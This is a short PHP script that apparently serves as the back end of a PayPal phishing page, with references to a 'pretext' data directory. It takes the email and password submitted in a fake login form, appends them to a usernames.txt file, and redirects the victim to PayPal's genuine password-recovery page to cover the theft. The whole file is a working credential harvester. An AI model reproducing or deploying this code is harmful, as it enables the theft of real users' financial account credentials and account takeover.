<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Paypal Username: " . $_POST['login_email'] . " Pass: " . $_POST['login_password'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://www.paypal.com/authflow/password-recovery/');
exit();
?>